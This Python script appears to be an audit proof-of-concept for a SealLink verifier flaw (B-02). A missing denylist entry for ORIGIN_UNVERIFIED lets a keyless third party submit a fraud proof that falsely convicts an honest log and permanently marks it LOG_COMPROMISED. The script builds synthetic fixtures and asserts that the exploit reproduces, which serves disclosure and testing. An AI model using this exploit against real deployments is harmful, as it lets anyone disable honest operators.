#!/usr/bin/env python3
"""PoC B-02 [BLOCKER]: D21-FIX-03 Second-Order Regression — Mode 4 cp_next_raw_hex Denylist
Omits ORIGIN_UNVERIFIED, Turning Honest Origin Adoption Into a Zero-Key Permanent LOG_COMPROMISED Kill-Switch.

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  tools/seallink_verifier.py:11702-11734 (_TRANSIENT_RAW_ERRS denylist vs _CONCLUSIVE_FRAUD_SIG_ERRS allowlist)

When D21-FIX-03 closed the Mode 4 `cp_next_raw_hex` dead zone (R20-6 B-04), it introduced a
hard-coded `_TRANSIENT_RAW_ERRS` denylist (lines 11702-11712) instead of reusing the existing
conclusive-error allowlist `self._CONCLUSIVE_FRAUD_SIG_ERRS` (line 10942). Crucially,
`_TRANSIENT_RAW_ERRS` omits `"ORIGIN_UNVERIFIED"` (as well as `"ORIGIN_BINDING_INVALID"`,
`"CHAIN_MISMATCH"`, `"CHAIN_DEPTH_INSUFFICIENT"`), and `seallink-log-fraud/1` has no `origin_bundle` field.

Consequence:
  Whenever an honest 0x14 log issuer adopts `link.origin = <oid>` between cp_1 (h=749100) and
  cp_2 (h=749105), ANY unprivileged third party holding ZERO keys can submit a Mode 4
  `invalid_checkpoint_chain` proof `(cp_prev=cp_1, cp_next_raw_hex=JCS(cp_2).hex())` with
  `origin_bundle=None`:
    1. `_auth_cp(cp_1)` succeeds at h=749100 (pre-origin).
    2. `verify_issuer_role_at_height(cp_2, origin_bundle=None)` returns `"ORIGIN_UNVERIFIED"`.
    3. `"ORIGIN_UNVERIFIED"` is NOT in `_TRANSIENT_RAW_ERRS`!
    4. `raw_sig_err is None` is False -> `lawful_basic = False` -> Mode 4 CONVICTS the honest log!
    5. `verify_log_fraud` returns ADMIT (`fraud_proven=True`) and writes a permanent durable
       `LOG_COMPROMISED` closure to `FencedJournal`, permanently killing both cp_1 and the honest log!

Runs with strict Draft 2020-12 JSON Schema validation (enforce_schemas=True, require_jsonschema=True).
Includes explicit POSITIVE EXPLOIT ASSERTION and NEGATIVE CONTROL.
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ChainView, FencedJournal, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def build_scenario() -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    blocks = {bh(h): h for h in range(748000, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    tip_hash = bh(tip_h)

    k_own = kp("notary-owner")
    k_role = kp("notary-role")
    k_log0 = kp("log-seal-0")
    k_log1 = kp("log-seal-1")
    k_log2 = kp("log-seal-2")
    k_fund = kp("fund")

    fund_txid = h32("fund-tx")
    w_in = {"prev_txid": fund_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_fund["cpk"]]}

    def mk_tx(txid: str, h: int, outputs: list[dict[str, Any]], inputs: list[dict[str, Any]] | None = None, version: int = 2) -> dict[str, Any]:
        return {
            "txid": txid,
            "version": version,
            "confirmed_height": h,
            "block_hash": bh(h),
            "block_time": block_times[str(h)],
            "confirmations": tip_h - h + 1,
            "inputs": inputs if inputs is not None else [w_in],
            "outputs": {str(o["vout"]): o for o in outputs},
        }

    txs: dict[str, Any] = {
        fund_txid: mk_tx(fund_txid, 748000, [{"vout": 0, "value_sat": 1000000, "script_pubkey_hex": k_fund["spk"]}], inputs=[]),
    }

    # Honest notary id/notary-org:
    #   h=748100: NAME_FIRSTUPDATE with link.notary (pre-origin)
    #   h=749100: cp_1 confirmed (pre-origin)
    #   h=749102: Honest operator adopts link.origin = <oid> on-chain!
    #   h=749105: cp_2 confirmed (100% lawful successor to cp_1, signed honestly by link.notary!)
    reg_txid = h32("notary-reg")
    adopt_txid = h32("notary-adopt-origin")
    reg_op = {"txid": reg_txid, "vout": 0}
    oid = h32("notary-honest-origin-id")

    val_pre = {"link": {"notary": k_role["xonly"]}}
    val_post = {"link": {"notary": k_role["xonly"], "origin": oid}}
    val_pre_b = json.dumps(val_pre, separators=(",", ":"), sort_keys=True).encode()
    val_post_b = json.dumps(val_post, separators=(",", ":"), sort_keys=True).encode()

    out_reg = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_own["spk"]), name=b"id/notary-org", rand=b"\x02" * 20, value=val_pre_b).hex()
    out_adopt = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_own["spk"]), name=b"id/notary-org", value=val_post_b).hex()

    txs[reg_txid] = mk_tx(reg_txid, 748100, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_reg}], version=0x7100)
    txs[adopt_txid] = mk_tx(
        adopt_txid,
        749102,
        [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_adopt}],
        inputs=[{"prev_txid": reg_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_own["cpk"]]}],
        version=0x7100,
    )

    updates = [
        {
            "op": "NAME_FIRSTUPDATE",
            "txid": reg_txid,
            "vout": 0,
            "confirmed_height": 748100,
            "block_hash": bh(748100),
            "output_script_hex": out_reg,
            "owner_policy": k_own["owner_pol"],
            "firstupdate_self_funded": True,
        },
        {
            "op": "NAME_UPDATE",
            "txid": adopt_txid,
            "vout": 0,
            "confirmed_height": 749102,
            "block_hash": bh(749102),
            "output_script_hex": out_adopt,
            "owner_policy": k_own["owner_pol"],
            "prev_input": {"txid": reg_txid, "vout": 0, "witness_policy": k_own["owner_pol"], "sighash_bytes": [0x01]},
        },
    ]

    gen_txid = h32("log-gen-tx")
    gen_op = {"txid": gen_txid, "vout": 0}
    txs[gen_txid] = mk_tx(gen_txid, 749000, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_log0["spk"]}])
    log_id = sl.compute_log_id("main", GENESIS, "notary", "id/notary-org", reg_op, gen_op)
    issuer_pin = {"name": "id/notary-org", "registration": reg_op, "owner_policy": k_own["owner_pol"], "role_policy": k_role["role_pol"]}
    smt_empty_root = sl.SMT_EMPTY_ROOT

    # Honest cp_1 (h=749100, pre-origin)
    cp1_txid = h32("cp1-tx")
    cp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": log_id,
        "role": "notary",
        "issuer": issuer_pin,
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": gen_op,
        "seq": 1,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": smt_empty_root,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "next_log_vout": 1,
        "next_log_policy": k_log1["owner_pol"],
        "terminal": False,
    }
    cp1_env = sign_env(cp1_p, k_role)
    cp1_sid = sl.checkpoint_state_id(cp1_p)
    txs[cp1_txid] = mk_tx(
        cp1_txid,
        749100,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_log1["spk"]},
        ],
        inputs=[{"prev_txid": gen_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_log0["cpk"]]}],
    )

    # 100% HONEST cp_2 (h=749105, post-origin adoption!)
    cp2_txid = h32("cp2-tx")
    cp2_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": log_id,
        "role": "notary",
        "issuer": issuer_pin,
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": {"txid": cp1_txid, "vout": 1},
        "prev_checkpoint_id": cp1_sid,
        "seq": 2,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": smt_empty_root,
        "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
        "next_log_vout": 1,
        "next_log_policy": k_log2["owner_pol"],
        "terminal": False,
    }
    cp2_env = sign_env(cp2_p, k_role)
    cp2_raw_bytes = sl.jcs_encode(cp2_env)
    txs[cp2_txid] = mk_tx(
        cp2_txid,
        749105,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_log2["spk"]},
        ],
        inputs=[{"prev_txid": cp1_txid, "prev_vout": 1, "witness": [DUMMY_DER, k_log1["cpk"]]}],
    )
    txs[gen_txid]["outputs"]["0"]["spent_by_txid"] = cp1_txid
    txs[cp1_txid]["outputs"]["1"]["spent_by_txid"] = cp2_txid

    cv = ChainView(
        {
            "network": "main",
            "genesis": GENESIS,
            "tip_height": tip_h,
            "tip_hash": tip_hash,
            "tip_header_time": now,
            "tip_first_sight": now,
            "clock_watermark": now - 600,
            "best_header_height": tip_h,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "now": now,
            "observed_at": now,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": tip_h, "hash": tip_hash},
                "end": {"height": tip_h, "hash": tip_hash},
            },
            "comparison_peers": [{"peer": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
            "blocks": blocks,
            "block_times": block_times,
            "txs": txs,
            "names": {
                "id/notary-org": {
                    "name": "id/notary-org",
                    "registration": reg_op,
                    "owner_policy": k_own["owner_pol"],
                    "expires_in": 35000,
                    "history_truncated": False,
                    "updates": updates,
                }
            },
        }
    )

    return {
        "chain": cv,
        "log_id": log_id,
        "gen_op": gen_op,
        "cp1_env": cp1_env,
        "cp1_txid": cp1_txid,
        "cp2_env": cp2_env,
        "cp2_txid": cp2_txid,
        "cp2_raw_hex": cp2_raw_bytes.hex(),
    }


def main() -> None:
    fx = build_scenario()
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    chain = fx["chain"]

    # -------------------------------------------------------------------------
    # NEGATIVE CONTROL:
    #   1) Honest pre-origin cp_1 ADMITs cleanly;
    #   2) Verifying honest post-origin cp_2 with origin_bundle=None refuses NON-CLOSING
    #      ORIGIN_UNVERIFIED (zero journal closures!).
    # -------------------------------------------------------------------------
    j_neg = FencedJournal(h32("j-neg"), write_token=1, chain_scope=CHAIN_SCOPE)
    r_cp1 = v.verify_log_checkpoint(fx["cp1_env"], fx["cp1_txid"], chain, journal=j_neg, is_head=False)
    r_cp2 = v.verify_log_checkpoint(fx["cp2_env"], fx["cp2_txid"], chain, journal=j_neg, origin_bundle=None)
    print(f"[NEGATIVE CONTROL] verify_log_checkpoint(cp_1): {r_cp1.verdict} {r_cp1.refusal_code}")
    print(f"[NEGATIVE CONTROL] verify_log_checkpoint(cp_2, origin_bundle=None): {r_cp2.verdict} {r_cp2.refusal_code} | closures={len(j_neg.closures)}")
    assert r_cp1.verdict == "ADMIT"
    assert r_cp2.verdict == "REFUSE" and r_cp2.refusal_code == "ORIGIN_UNVERIFIED"
    assert len(j_neg.closures) == 0

    # -------------------------------------------------------------------------
    # POSITIVE EXPLOIT:
    #   Unprivileged third party submits Mode 4 fraud proof with honest cp_1 and
    #   cp_next_raw_hex = JCS(honest cp_2).hex(), withholding origin_bundle (note
    #   seallink-log-fraud/1 schema has NO origin_bundle field!).
    #   Because ORIGIN_UNVERIFIED is missing from _TRANSIENT_RAW_ERRS (line 11702),
    #   verify_log_fraud FALSELY CONVICTS the honest log and writes durable LOG_COMPROMISED!
    # -------------------------------------------------------------------------
    fraud_exploit = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": fx["log_id"],
        "genesis_seal_outpoint": fx["gen_op"],
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_prev": fx["cp1_env"],
        "cp_prev_txid": fx["cp1_txid"],
        "cp_next_txid": fx["cp2_txid"],
        "cp_next_raw_hex": fx["cp2_raw_hex"],
    }
    j_exp = FencedJournal(h32("j-exp"), write_token=1, chain_scope=CHAIN_SCOPE)
    res_exp = v.verify_log_fraud(fraud_exploit, chain, journal=j_exp, origin_bundle=None)
    print(f"[POSITIVE EXPLOIT] verify_log_fraud(Mode 4 cp_next_raw_hex=honest cp_2): {res_exp.verdict} {res_exp.refusal_code} | fraud_proven={res_exp.details.get('fraud_proven')} | closures={len(j_exp.closures)}")
    assert res_exp.verdict == "ADMIT" and res_exp.details.get("fraud_proven") is True, f"Exploit did not reproduce: {res_exp}"
    assert len(j_exp.closures) == 1

    # Confirm honest pre-origin cp_1 is now PERMANENTLY dead (LOG_COMPROMISED)!
    r_cp1_after = v.verify_log_checkpoint(fx["cp1_env"], fx["cp1_txid"], chain, journal=j_exp, is_head=False)
    print(f"[POST-EXPLOIT]     Honest pre-origin cp_1 after false conviction: {r_cp1_after.verdict} {r_cp1_after.refusal_code}")
    assert r_cp1_after.verdict == "REFUSE" and r_cp1_after.refusal_code == "LOG_COMPROMISED"
    print("B-02 REPRODUCED SUCCESSFULLY.")


if __name__ == "__main__":
    main()
